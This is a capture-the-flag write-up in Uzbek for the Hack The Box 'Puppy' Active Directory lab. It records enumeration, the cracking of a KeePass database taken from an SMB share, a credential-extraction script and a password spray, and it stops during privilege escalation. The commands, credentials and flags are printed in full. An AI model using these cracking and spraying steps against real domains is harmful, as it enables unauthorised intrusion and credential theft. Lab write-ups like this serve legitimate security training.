# Writeup Anonymous Puppy

> Imported from `/mnt/hgfs/CTF/HTB/writeup_anonymous_Puppy.pdf`
> Category: `misc`

## Page 1

Puppy
        Umumiy Ma’lumotlar
         IP address                                      xx.xx.xx.xx

                                                         Microsoft Windows Server 2022
         Operatsion Tizim Nomi (Distribution)
                                                         Standard
         Operatsion Tizim Kernel Verisyasi               10.0.20348 N/A Build 20348

                                                         Microsoft HTTPAPI httpd 2.0
         Web Server dasturi va Versiyasi
                                                         (SSDP/UPnP)

                                                         53, 88, 111, 135, 139, 389, 445,
         Ochiq Portlar                                   464, 593, 636, 2049, 3260,
                                                         3268, 3269, 5985



        Topilgan Flaglar

         💡      Flag ni belgilangan bo’limga nusxa ko’chirib tashlang. Bundan tashqari flag topilgan ekran screenshotini ham
                ushbu bo’limga tashlang.



          User Flag


             💡        User Flag: b45203f370ae16d7f2e70540f2023a764




Puppy                                                                                                                          1

## Page 2

Root Flag


           💡    Root Flag: 2ceb313f373dab54d3eb28e0ed2d6f762




        Toplgan Zaifliklar

         💡   Har bitta topilgan zaiflikni shu yerda to’ldirib, u haqida batafsil malumot olish uchun link qoldirasiz. U zaiflik
             nimalarga saba bo’lishi va qaysi explit orqali buzilishinni ham shu yerda tushuntirib berishingiz kerak. Birnchida
             keltirilgan zaiflik bu sizga misol sifatida keltirilgan. Nechta zaiflik topa olsangiz barchasini kiriting.




                          Ushbu CVE x dasturining 2.X.X-versiyasida mavjud
                                                                                        Exploit linki berilishi
                          bo’lib, hujumchiga X hujumni amalga oshirishga yordam
        CVE-XXXX-XXXX                                                                   kerak agar mavjud
                          beradi. Bu zaiflik X zailik deb ataladi. Ushu havola orqali
                                                                                        bo’lsa
                          batafsil o’rganib chiqish mumkin. [Link qoldirasiz.]




Puppy                                                                                                                             2

## Page 3

Hisobot

         💡     Har bitta bosqichda qilgan ishlaringizni batafsil, screenshotlar, foydalanilgan explitlar bilan tushuntirib yozing.



          Enumeration (Ma’lumot to’plash)
         As is common in real life pentests, you will start the Puppy box with credentials for the following account: levi.james /
         KingofAkron2025!

         user va password berilgan
         user: levi.james
         password: KingofAkron2025!


                     ㉿
           ┌──(kali kali)-[~]
           └─$ nmap -A xx.xx.xx.xx --min-rate 10000
           Starting Nmap 7.95 ( https://nmap.org ) at 2025-05-17 15:00 EDT
           Nmap scan report for xx.xx.xx.xx
           Host is up (0.097s latency).
           Not shown: 985 filtered tcp ports (no-response)
           Bug in iscsi-info: no string output.
           PORT STATE SERVICE       VERSION
           53/tcp open domain     Simple DNS Plus
           88/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2025-05-18 02:00:50Z)
           111/tcp open rpcbind  2-4 (RPC #100000)
           | rpcinfo:
           | program version       port/proto service
           | 100000 2,3,4          111/tcp rpcbind
           | 100000 2,3,4          111/tcp6 rpcbind
           | 100000 2,3,4          111/udp rpcbind
           |   100000 2,3,4       111/udp6 rpcbind
           |   100003 2,3        2049/udp nfs
           |   100003 2,3        2049/udp6 nfs
           |   100005 1,2,3      2049/udp mountd
           |   100005 1,2,3      2049/udp6 mountd
           |   100021 1,2,3,4    2049/tcp nlockmgr
           |   100021 1,2,3,4    2049/tcp6 nlockmgr
           |   100021 1,2,3,4    2049/udp nlockmgr
           |   100021 1,2,3,4 2049/udp6 nlockmgr
           |   100024 1      2049/tcp status
           |   100024 1      2049/tcp6 status
           |   100024 1      2049/udp status
           |_ 100024 1      2049/udp6 status
           135/tcp open msrpc      Microsoft Windows RPC
           139/tcp open netbios-ssn Microsoft Windows netbios-ssn
           389/tcp open ldap      Microsoft Windows Active Directory LDAP (Domain: PUPPY.HTB0., Site: Default-First-Site-
           Name)




Puppy                                                                                                                                3

## Page 4

445/tcp open microsoft-ds?
         464/tcp open kpasswd5?
         593/tcp open ncacn_http Microsoft Windows RPC over HTTP 1.0
         636/tcp open tcpwrapped
         2049/tcp open nlockmgr   1-4 (RPC #100021)
         3260/tcp open iscsi?
         3268/tcp open ldap     Microsoft Windows Active Directory LDAP (Domain: PUPPY.HTB0., Site: Default-First-Site
         -Name)
         3269/tcp open tcpwrapped
         5985/tcp open http       Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
         |_http-server-header: Microsoft-HTTPAPI/2.0
         |_http-title: Not Found
         Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
         Device type: general purpose
         Running (JUST GUESSING): Microsoft Windows 2022|2012|2016 (89%)
         OS CPE: cpe:/o:microsoft:windows_server_2022 cpe:/o:microsoft:windows_server_2012:r2 cpe:/o:microsoft:window
         s_server_2016
         Aggressive OS guesses: Microsoft Windows Server 2022 (89%), Microsoft Windows Server 2012 R2 (85%), Microso
         ft Windows Server 2016 (85%)
         No exact OS matches for host (test conditions non-ideal).
         Network Distance: 2 hops
         Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows

         Host script results:
         | smb2-time:
         | date: 2025-05-18T02:02:51
         |_ start_date: N/A
         |_clock-skew: 7h00m01s
         | smb2-security-mode:
         | 3:1:1:
         |_   Message signing enabled and required

         TRACEROUTE (using port 445/tcp)
         HOP RTT  ADDRESS
         1 96.82 ms xx.xx.xx.xx
         2 96.78 ms xx.xx.xx.xx

         OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
         Nmap done: 1 IP address (1 host up) scanned in 176.71 seconds

        crackmapexec bilan userlarni scan qilamiz password va userdan foydalanib

         ┌──(kali   ㉿kali)-[~]
         └─$ sudo crackmapexec smb xx.xx.xx.xx -u levi.james -p 'KingofAkron2025!' --users
         SMB     xx.xx.xx.xx 445 DC            [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.H
         TB) (signing:True) (SMBv1:False)
         SMB         xx.xx.xx.xx   445   DC        [+] PUPPY.HTB\levi.james:KingofAkron2025!
         SMB         xx.xx.xx.xx   445   DC        [+] Enumerated domain user(s)
         SMB         xx.xx.xx.xx   445   DC        PUPPY.HTB\steph.cooper_adm             badpwdcount: 5 desc:
         SMB         xx.xx.xx.xx   445   DC        PUPPY.HTB\steph.cooper               badpwdcount: 5 desc:
         SMB         xx.xx.xx.xx   445   DC        PUPPY.HTB\jamie.williams            badpwdcount: 5 desc:
         SMB         xx.xx.xx.xx   445   DC        PUPPY.HTB\adam.silver               badpwdcount: 0 desc:
         SMB         xx.xx.xx.xx   445   DC        PUPPY.HTB\ant.edwards                badpwdcount: 0 desc:
         SMB         xx.xx.xx.xx   445   DC       PUPPY.HTB\levi.james               badpwdcount: 0 desc:




Puppy                                                                                                                    4

## Page 5

SMB      xx.xx.xx.xx 445         DC            PUPPY.HTB\krbtgt            badpwdcount: 0 desc: Key Distribution
          Center Service Account
          SMB       xx.xx.xx.xx 445 DC            PUPPY.HTB\Guest                    badpwdcount: 0 desc: Built-in account
          for guest access to the computer/domain
          SMB        xx.xx.xx.xx    445    DC            PUPPY.HTB\Administrator        badpwdcount: 0 desc: Built-in accou
          nt for administering the computer/domain



        DC.PUPPY.HTB PUPPY.HTB domen va domencontrollerni /etc/hosts ga qo’shamiz

                   ㉿
          ┌──(kali kali)-[~]
          └─$ echo "xx.xx.xx.xx DC.PUPPY.HTB PUPPY.HTB" | sudo tee -a /etc/hosts
          10.10.11.70 DC.PUPPY.HTB PUPPY.HTB

        userlarni ajratib bitta users.txt yozib olamiz


                   ㉿
          ┌──(kali kali)-[~/Desktop/HTB/Puppy]
          └─$ nxc smb PUPPY.HTB -u 'levi.james' -p 'KingofAkron2025!' --rid-brute | grep "SidTypeUser" | awk -F '\\' '{print
          $2}' | awk '{print $1}' > users.txt

          ┌──(kali ㉿kali)-[~/Desktop/HTB/Puppy]
          └─$ cat users.txt
          Administrator
          Guest
          krbtgt
          DC$
          levi.james
          ant.edwards
          adam.silver
          jamie.williams
          steph.cooper
          steph.cooper_adm

        /etc/resolv.conf ga domencontroller ipsini qo’yamiz va bloodhound-python bilan scan qilamiz

          ┌──(kali ㉿kali)-[~/Desktop/HTB/Puppy]
          └─$ sudo nano /etc/resolv.conf

          ┌──(kali ㉿kali)-[~/Desktop/HTB/Puppy]
          └─$ cat /etc/resolv.conf
          nameserver xx.xx.xx.xx
          nameserver 8.8.8.8
          nameserver 1.1.1.1
          nameserver 192.168.0.1


                   ㉿
          ┌──(kali kali)-[~/Desktop/HTB/Puppy]
          └─$ bloodhound-python -dc DC.PUPPY.HTB -u 'levi.james' -p 'KingofAkron2025!' -d PUPPY.HTB -c All -o bloodho
          und_results.json -ns xx.xx.xx.xx
          INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
          INFO: Found AD domain: puppy.htb
          INFO: Getting TGT for user
          WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: Kerberos SessionError: KRB_AP_
          ERR_SKEW(Clock skew too great)
          INFO: Connecting to LDAP server: DC.PUPPY.HTB




Puppy                                                                                                                          5

## Page 6

INFO: Found 1 domains
          INFO: Found 1 domains in the forest
          INFO: Found 1 computers
          INFO: Connecting to LDAP server: DC.PUPPY.HTB
          INFO: Found 10 users
          INFO: Found 56 groups
          INFO: Found 3 gpos
          INFO: Found 3 ous
          INFO: Found 19 containers
          INFO: Found 0 trusts
          INFO: Starting computer enumeration with 10 workers
          INFO: Querying computer: DC.PUPPY.HTB
          INFO: Done in 00M 19S




        Bizning userda Developers guruhiga GenericWrite huquqi bor lekin bu bilan davom eta olmaymiz shuning uchun
        chuquroq qidiramiz
        Exploitation (Buzib kirish)
        crackmapexec bilan mavjud bo‘lgan file shares (ulashilgan papkalar) ro‘yxatini ko’ramiz


                  ㉿
          ┌──(kali kali)-[~/Desktop/HTB/Puppy]
          └─$ sudo crackmapexec smb xx.xx.xx.xx -u levi.james -p 'KingofAkron2025!' --shares
          SMB      xx.xx.xx.xx    445   DC         [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HT
          B) (signing:True) (SMBv1:False)
          SMB       xx.xx.xx.xx 445 DC              [+] PUPPY.HTB\levi.james:KingofAkron2025!
          SMB      xx.xx.xx.xx    445   DC          [+] Enumerated shares
          SMB      xx.xx.xx.xx    445   DC          Share      Permissions       Remark
          SMB      xx.xx.xx.xx    445   DC          -----        -----------   ------
          SMB      xx.xx.xx.xx    445 DC           ADMIN$                    Remote Admin
          SMB      xx.xx.xx.xx    445 DC           C$                     Default share
          SMB      xx.xx.xx.xx    445   DC          DEV                    DEV-SHARE for PUPPY-DEVS
          SMB      xx.xx.xx.xx    445   DC          IPC$     READ              Remote IPC
          SMB      xx.xx.xx.xx    445   DC          NETLOGON    READ              Logon server share
          SMB      xx.xx.xx.xx    445   DC          SYSVOL         READ          Logon server share

        Bizda DEV share qilingan unga kirishga harakat qilamiz




Puppy                                                                                                                   6

## Page 7

┌──(kali      ㉿kali)-[~/Desktop/HTB/Puppy]
          └─$ smbclient \\\\xx.xx.xx.xx\\DEV -U "levi.james"
          Password for [WORKGROUP\levi.james]:
          Try "help" to get a list of possible commands.
          smb: \> dir
           .                        DR       0 Sun Mar 23 03:07:57 2025
           ..                 D    0 Sat Mar 8 11:52:57 2025
           KeePassXC-2.7.9-Win64.msi      A 34394112 Sun Mar 23 03:09:12 2025
           Projects                      D       0 Sat Mar 8 11:53:36 2025
           recovery.kdbx                     A    2677 Tue Mar 11 22:25:46 2025

                   5080575 blocks of size 4096. 1545105 blocks available
          smb: \> get recovery.kdbx
          getting file \recovery.kdbx of size 2677 as recovery.kdbx (6.8 KiloBytes/sec) (average 6.8 KiloBytes/sec)
          smb: \>

        recovery.kdbx crack qilishga harakat qilamiz


                        ㉿
          ┌──(kali kali)-[~/Desktop/HTB/Puppy]
          └─$ sudo apt install keepassxc


                        ㉿
          ┌──(kali kali)-[~/Desktop/HTB/Puppy]
          └─$ wget https://raw.githubusercontent.com/r3nt0n/keepass4brute/master/keepass4brute.sh

          ┌──(kali      ㉿kali)-[~/Desktop/HTB/Puppy]
          └─$ chmod +x keepass4brute.sh

          ┌──(kali      ㉿kali)-[~/Desktop/HTB/Puppy]
          └─$ ./keepass4brute.sh recovery.kdbx /usr/share/wordlists/rockyou.txt

          keepass4brute 1.3 by r3nt0n
          https://github.com/r3nt0n/keepass4brute

          [+] Words tested: 38/14344394 - Attempts per minute: 63 - Estimated time remaining: 22 weeks, 4 days
          [+] Current attempt: liver...

          [*] Password found: liver....


        liverpool passwordni topdik

        recovery.kdbx   faylidagi parollar va ma’lumotlarni XML formatida keepass_dump.xml fayliga chiqaramiz


                        ㉿
          ┌──(kali kali)-[~/Desktop/HTB/Puppy]
          └─$ keepassxc-cli export --format=xml recovery.kdbx > keepass_dump.xml
          Enter password to unlock recovery.kdbx: liver...


          ┌──(kali      ㉿kali)-[~/Desktop/HTB/Puppy]
          └─$ ll
          total 32
          -rw-rw-r-- 1 kali kali 0 May 17 15:30 hash.txt
          -rwxrwxr-x 1 kali kali 2820 May 17 15:34 keepass4brute.sh
          -rw-rw-r-- 1 kali kali 12960 May 17 15:47 keepass_dump.xml
          drwxrwxr-x 3 kali kali 4096 May 17 15:38 mod0keecrack




Puppy                                                                                                                 7

## Page 8

-rw-r--r-- 1 kali kali 2677 May 17 15:23 recovery.kdbx
          -rw-rw-r-- 1 kali kali 111 May 17 15:09 users.txt

        endi keepass_dump.xml o’qimiz


                   ㉿
          ┌──(kali kali)-[~/Desktop/HTB/Puppy]
          └─$ head keepass_dump.xml
          <?xml version="1.0" encoding="UTF-8" standalone="yes"?>
          <KeePassFile>
              <Meta>
                  <Generator>KeePassXC</Generator>
                     <DatabaseName>recovery</DatabaseName>
                     <DatabaseNameChanged>HqBg3w4AAAA=</DatabaseNameChanged>
                     <DatabaseDescription>recover AD members, incase of lost credentials</DatabaseDescription>
                     <DatabaseDescriptionChanged>HqBg3w4AAAA=</DatabaseDescriptionChanged>
                     <DefaultUserName/>
                     <DefaultUserNameChanged>+Z9g3w4AAAA=</DefaultUserNameChanged>



        Skript KeePass bilan XML eksportidan foydalanuvchi nomlari va parollarni chiqaramiz


                   ㉿
          ┌──(kali kali)-[~/Desktop/HTB/Puppy]
          └─$ cat extract_keepass.py
          import xml.etree.ElementTree as ET


          tree = ET.parse('keepass_dump.xml')
          root = tree.getroot()


          for entry in root.iter('Entry'):
            username = None
            password = None
            for string in entry.findall('String'):
              key = string.find('Key').text
               value = string.find('Value').text
               if key == 'UserName':
                  username = value
               elif key == 'Password':
                 password = value
            if username or password:
               print(f"User: {username}, Password: {password}")


        chiqarib passwordlarni passwords_only.txt filega saqlaymiz


                   ㉿
          ┌──(kali kali)-[~/Desktop/HTB/Puppy]
          └─$ python3 extract_keepass.py | awk -F'Password: ' '{print $2}' > passwords_only.txt


          ┌──(kali ㉿kali)-[~/Desktop/HTB/Puppy]
          └─$ ll
          total 40
          -rw-rw-r-- 1 kali kali 498 May 17 15:54 extract_keepass.py
          -rw-rw-r-- 1 kali kali 0 May 17 15:30 hash.txt
          -rwxrwxr-x 1 kali kali 2820 May 17 15:34 keepass4brute.sh
          -rw-rw-r-- 1 kali kali 12960 May 17 15:47 keepass_dump.xml
          drwxrwxr-x 3 kali kali 4096 May 17 15:38 mod0keecrack




Puppy                                                                                                            8

## Page 9

-rw-rw-r-- 1 kali kali   99 May 17 15:55 passwords_only.txt
         -rw-rw-r-- 1 kali kali   0 May 17 15:53 passwords.txt
         -rw-r--r-- 1 kali kali 2677 May 17 15:23 recovery.kdbx
         -rw-rw-r-- 1 kali kali 111 May 17 15:09 users.txt


                  ㉿
         ┌──(kali kali)-[~/Desktop/HTB/Puppy]
         └─$ cat passwords_only.txt
         JamieLove2025!
         HJKL2025!
         HJKL2025!
         Antman2025!
         Antman2025!
         Steve2025!
         Steve2025!
         ILY2025!
         ILY2025!

        crackmapexec bilan password spraying qilamiz


                  ㉿
         ┌──(kali kali)-[~/Desktop/HTB/Puppy]
         └─$ crackmapexec smb 10.10.11.70 -u users.txt -p passwords_only.txt --continue-on-success
         SMB       10.10.11.70 445 DC              [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HT
         B) (signing:True) (SMBv1:False)
         SMB       10.10.11.70 445 DC              [-] PUPPY.HTB\Administrator:JamieLove2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\Administrator:HJKL2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\Administrator:HJKL2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\Administrator:Antman2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\Administrator:Antman2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\Administrator:Steve2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\Administrator:Steve2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\Administrator:ILY2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\Administrator:ILY2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\Guest:JamieLove2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\Guest:HJKL2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\Guest:HJKL2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\Guest:Antman2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\Guest:Antman2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\Guest:Steve2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\Guest:Steve2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\Guest:ILY2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\Guest:ILY2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\krbtgt:JamieLove2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\krbtgt:HJKL2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\krbtgt:HJKL2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\krbtgt:Antman2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\krbtgt:Antman2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\krbtgt:Steve2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\krbtgt:Steve2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\krbtgt:ILY2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\krbtgt:ILY2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\DC$:JamieLove2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\DC$:HJKL2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\DC$:HJKL2025! STATUS_LOGON_FAILURE
         SMB        10.10.11.70   445   DC         [-] PUPPY.HTB\DC$:Antman2025! STATUS_LOGON_FAILURE




Puppy                                                                                                                   9

## Page 10

SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\DC$:Antman2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\DC$:Steve2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\DC$:Steve2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\DC$:ILY2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\DC$:ILY2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\levi.james:JamieLove2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\levi.james:HJKL2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\levi.james:HJKL2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\levi.james:Antman2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\levi.james:Antman2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\levi.james:Steve2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\levi.james:Steve2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\levi.james:ILY2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\levi.james:ILY2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\ant.edwards:JamieLove2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\ant.edwards:HJKL2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\ant.edwards:HJKL2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [+] PUPPY.HTB\ant.edwards:Antman2025!
        SMB    10.10.11.70   445   DC   [+] PUPPY.HTB\ant.edwards:Antman2025!
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\ant.edwards:Steve2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] Connection Error: The NETBIOS connection with the remote host timed
        out.
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\ant.edwards:ILY2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\ant.edwards:ILY2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\adam.silver:JamieLove2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\adam.silver:HJKL2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\adam.silver:HJKL2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\adam.silver:Antman2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\adam.silver:Antman2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\adam.silver:Steve2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\adam.silver:Steve2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\adam.silver:ILY2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\adam.silver:ILY2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\jamie.williams:JamieLove2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\jamie.williams:HJKL2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\jamie.williams:HJKL2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\jamie.williams:Antman2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\jamie.williams:Antman2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\jamie.williams:Steve2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\jamie.williams:Steve2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\jamie.williams:ILY2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\jamie.williams:ILY2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\steph.cooper:JamieLove2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\steph.cooper:HJKL2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\steph.cooper:HJKL2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\steph.cooper:Antman2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\steph.cooper:Antman2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\steph.cooper:Steve2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\steph.cooper:Steve2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\steph.cooper:ILY2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\steph.cooper:ILY2025! STATUS_LOGON_FAILURE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\steph.cooper_adm:JamieLove2025! STATUS_LOGON_FAIL
        URE
        SMB    10.10.11.70   445   DC   [-] PUPPY.HTB\steph.cooper_adm:HJKL2025! STATUS_LOGON_FAILURE




Puppy                                                                                                             10

## Page 11

SMB      10.10.11.70   445   DC        [-] PUPPY.HTB\steph.cooper_adm:HJKL2025! STATUS_LOGON_FAILURE
         SMB      10.10.11.70   445   DC        [-] PUPPY.HTB\steph.cooper_adm:Antman2025! STATUS_LOGON_FAILUR
         E
         SMB      10.10.11.70   445   DC        [-] PUPPY.HTB\steph.cooper_adm:Antman2025! STATUS_LOGON_FAILUR
         E
         SMB      10.10.11.70   445   DC        [-] PUPPY.HTB\steph.cooper_adm:Steve2025! STATUS_LOGON_FAILURE
         SMB      10.10.11.70   445   DC        [-] PUPPY.HTB\steph.cooper_adm:Steve2025! STATUS_LOGON_FAILURE
         SMB      10.10.11.70   445   DC        [-] PUPPY.HTB\steph.cooper_adm:ILY2025! STATUS_LOGON_FAILURE
         SMB      10.10.11.70   445   DC        [-] PUPPY.HTB\steph.cooper_adm:ILY2025! STATUS_LOGON_FAILURE


        [+] PUPPY.HTB\ant.edwards:Antman2025!
        Antman2025!


                 ㉿
         ┌──(kali kali)-[~/Desktop/HTB/Puppy/edward]
         └─$ bloodhound-python -dc DC.PUPPY.HTB -u 'ant.edwards' -p 'Antman2025!' -d PUPPY.HTB -c All -o bloodhoun
         d_results.json -ns xx.xx.xx.xx
         INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
         INFO: Found AD domain: puppy.htb
         INFO: Getting TGT for user
         WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: Kerberos SessionError: KRB_AP_
         ERR_SKEW(Clock skew too great)
         INFO: Connecting to LDAP server: DC.PUPPY.HTB
         INFO: Found 1 domains
         INFO: Found 1 domains in the forest
         INFO: Found 1 computers
         INFO: Connecting to LDAP server: DC.PUPPY.HTB
         INFO: Found 10 users
         INFO: Found 56 groups
         INFO: Found 3 gpos
         INFO: Found 3 ous
         INFO: Found 19 containers
         INFO: Found 0 trusts
         INFO: Starting computer enumeration with 10 workers
         INFO: Querying computer: DC.PUPPY.HTB
         INFO: Done in 00M 20S




Puppy                                                                                                                      11

## Page 12

㉿
        ┌──(kali kali)-[~/Desktop/HTB/Puppy]
        └─$ bloodyAD --host xx.xx.xx.xx -d PUPPY.HTB -u Ant.Edwards -p 'Antman2025!' get writable --detail


        distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=PUPPY,DC=HTB
        url: WRITE
        wWWHomePage: WRITE

        distinguishedName: CN=Anthony J. Edwards,DC=PUPPY,DC=HTB
        thumbnailPhoto: WRITE
        pager: WRITE
        mobile: WRITE
        homePhone: WRITE
        userSMIMECertificate: WRITE
        msDS-ExternalDirectoryObjectId: WRITE
        msDS-cloudExtensionAttribute20: WRITE
        msDS-cloudExtensionAttribute19: WRITE
        msDS-cloudExtensionAttribute18: WRITE
        msDS-cloudExtensionAttribute17: WRITE
        msDS-cloudExtensionAttribute16: WRITE
        msDS-cloudExtensionAttribute15: WRITE
        msDS-cloudExtensionAttribute14: WRITE
        msDS-cloudExtensionAttribute13: WRITE
        msDS-cloudExtensionAttribute12: WRITE
        msDS-cloudExtensionAttribute11: WRITE
        msDS-cloudExtensionAttribute10: WRITE
        msDS-cloudExtensionAttribute9: WRITE
        msDS-cloudExtensionAttribute8: WRITE
        msDS-cloudExtensionAttribute7: WRITE
        msDS-cloudExtensionAttribute6: WRITE
        msDS-cloudExtensionAttribute5: WRITE
        msDS-cloudExtensionAttribute4: WRITE
        msDS-cloudExtensionAttribute3: WRITE
        msDS-cloudExtensionAttribute2: WRITE
        msDS-cloudExtensionAttribute1: WRITE
        msDS-GeoCoordinatesLongitude: WRITE
        msDS-GeoCoordinatesLatitude: WRITE
        msDS-GeoCoordinatesAltitude: WRITE




Puppy                                                                                                        12

## Page 13

msDS-AllowedToActOnBehalfOfOtherIdentity: WRITE
        msPKI-CredentialRoamingTokens: WRITE
        msDS-FailedInteractiveLogonCountAtLastSuccessfulLogon: WRITE
        msDS-FailedInteractiveLogonCount: WRITE
